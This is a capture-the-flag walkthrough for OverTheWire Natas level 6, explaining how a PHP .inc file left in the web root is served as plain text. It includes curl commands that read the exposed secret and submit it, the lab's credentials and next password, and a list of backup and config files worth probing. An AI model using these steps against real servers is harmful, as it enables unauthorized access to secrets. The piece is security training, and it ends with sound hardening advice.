---
title: "OverTheWire Natas — Level 5 → 6"
description: "A step by step tutorial for OverTheWire Natas Level 5 → 6."
pubDate: "2024-02-03"
slug: "overTheWire-Natas-Level-5-to-6"
category: "Web"
series: "natas"
seriesOrder: 6
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "recon"]
officialUrl: "https://overthewire.org/wargames/natas/natas6.html"
comments: true
readingTime: 3
---

## Login

URL: [http://natas6.natas.labs.overthewire.org](http://natas6.natas.labs.overthewire.org)

Credentials: **natas6:0RoJwHdSKWFTYR5WuiAewauSuNaBXned**

![homepage](/assets/images/natas/level-5-to-6/file.jpg)

## Task

The page asks for a **secret**. If the secret is correct, it will reveal the password for **natas7**. Unlike the previous cookie challenge, there’s nothing interesting hiding in headers—the clue sits inside the server-side source link right on the page.

## Under the hood: PHP `include` vs. static file serving

At first glance, putting `$secret` in a separate file like `includes/secret.inc` looks organized. The bug comes from how the web server (Apache) treats `.php` files versus `.inc` files inside the web root:

```text
Request 1: GET /index.php
  Apache -> sees .php -> hands off to PHP engine -> include("includes/secret.inc")
         -> runs PHP locally, never exposes source -> sends HTML to client

Request 2: GET /includes/secret.inc
  Apache -> sees .inc (NOT mapped to PHP handler) -> treats as static text file
         -> streams raw bytes of secret.inc directly to the browser!
```

When `index.php` executes `include "includes/secret.inc";`, the PHP interpreter reads that file off disk and evaluates its code inside the same server process—the client only ever sees the final `print` output.

Requesting `/includes/secret.inc` directly over HTTP is a completely different code path. Unless the server explicitly registers `.inc` with the PHP handler or denies HTTP access to `includes/`, Apache serves it as plain text—handing us the exact variable definition. (And even if `.inc` *were* executed as PHP, putting config files inside `DocumentRoot` is fragile the moment a server upgrade resets a handler rule.)

**Further reading:**

* <a href="https://www.php.net/manual/en/function.include.php" target="_blank" rel="noopener">PHP: include</a>
* <a href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Methods/POST" target="_blank" rel="noopener">HTTP POST method</a>

## Solution

1. **Open the provided source**

   Click **“View sourcecode”** on the page (`index-source.html`).

   ```php
   <?php
   include "includes/secret.inc";

   if (array_key_exists("submit", $_POST)) {
     if ($secret == $_POST['secret']) {
       print "Access granted. The password for natas7 is <censored>";
     } else {
       print "Wrong secret";
     }
   }
   ?>
   ```

   ![view-source](/assets/images/natas/level-5-to-6/source.jpg)

   *Why this catches our eye:* `includes/secret.inc` is referenced by a relative path inside the web directory, and `$secret` isn’t defined anywhere else in `index.php`.

   *(Side note for PHP nerds: notice `$secret == $_POST['secret']` uses loose comparison `==` instead of `===`, though since we can just grab the literal string, we don’t even need type juggling here.)*

2. **Read the included file directly**

   Visit:

   ```text
   http://natas6.natas.labs.overthewire.org/includes/secret.inc
   ```

   Depending on your browser, the page might look blank at first because `<?php ... ?>` gets parsed as an unknown HTML tag—open **View Page Source** (`Ctrl+U`) or inspect the raw response to see:

   ```php
   <?php
   $secret = "FOEIUWHGFEEUHFUOIVUOIU";
   ?>
   ```

   ![secret.inc](/assets/images/natas/level-5-to-6/secret.jpg)

3. **Submit the secret**

   Paste the secret value from `secret.inc` into the form and press **Submit**.

   ![success](/assets/images/natas/level-5-to-6/success.jpg)

   The page prints the password for **natas7**.

## Skipping the browser with `curl`

You can fetch the secret and submit the POST form straight from a terminal:

```bash
# 1. Grab the raw contents of secret.inc
curl -s -u natas6:0RoJwHdSKWFTYR5WuiAewauSuNaBXned \
  http://natas6.natas.labs.overthewire.org/includes/secret.inc

# 2. POST the extracted secret (include submit=Submit!)
curl -s -u natas6:0RoJwHdSKWFTYR5WuiAewauSuNaBXned \
  -d "secret=<EXTRACTED_SECRET>&submit=Submit" \
  http://natas6.natas.labs.overthewire.org/
```

Notice `-d` must include `submit=Submit` because the PHP code checks `if (array_key_exists("submit", $_POST))` before even looking at `$_POST['secret']`.

## Password

```text
bmg8SvU1LizuWjx3y7xkNERkHxGre0GS
```

## Gotchas

* **Blank page on `/includes/secret.inc`?** → Browsers treat `<?php ... ?>` as an HTML/XML processing tag and hide it during rendering. Press `Ctrl+U` (View Source) or use `curl` so you see the raw response body.
* **Getting “Wrong secret”?** → Copy only the string inside the quotes (no trailing spaces or newlines).
* **Nothing prints when testing with `curl`?** → Remember `submit=Submit` in the POST body—without that key, `array_key_exists("submit", $_POST)` evaluates to `false` and the script skips the check silently.
* **404 on the path?** → Linux paths are case-sensitive: `/includes/secret.inc`.

## Why this matters in production

In real engagements, this exact pattern shows up constantly—not just with `.inc` files, but with `.env`, `config.php.bak`, `wp-config.php~`, or an exposed `.git/` directory accidentally deployed inside `/var/www/html`. Two simple rules eliminate the whole bug class:

1. **Store sensitive includes outside the web root** (for example, `/var/www/config/secret.inc` included via `../config/secret.inc` while `DocumentRoot` points to `/var/www/public`).
2. **Block direct HTTP access** to helper extensions and internal folders in Apache/Nginx (`FilesMatch "\.(inc|bak|env|sql)$"` → `Require all denied`), and avoid hardcoding secrets in PHP source altogether by loading them from environment variables.

---

**Great work 🎉** You traced an included file, grabbed the secret, and used it to unlock **natas7**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
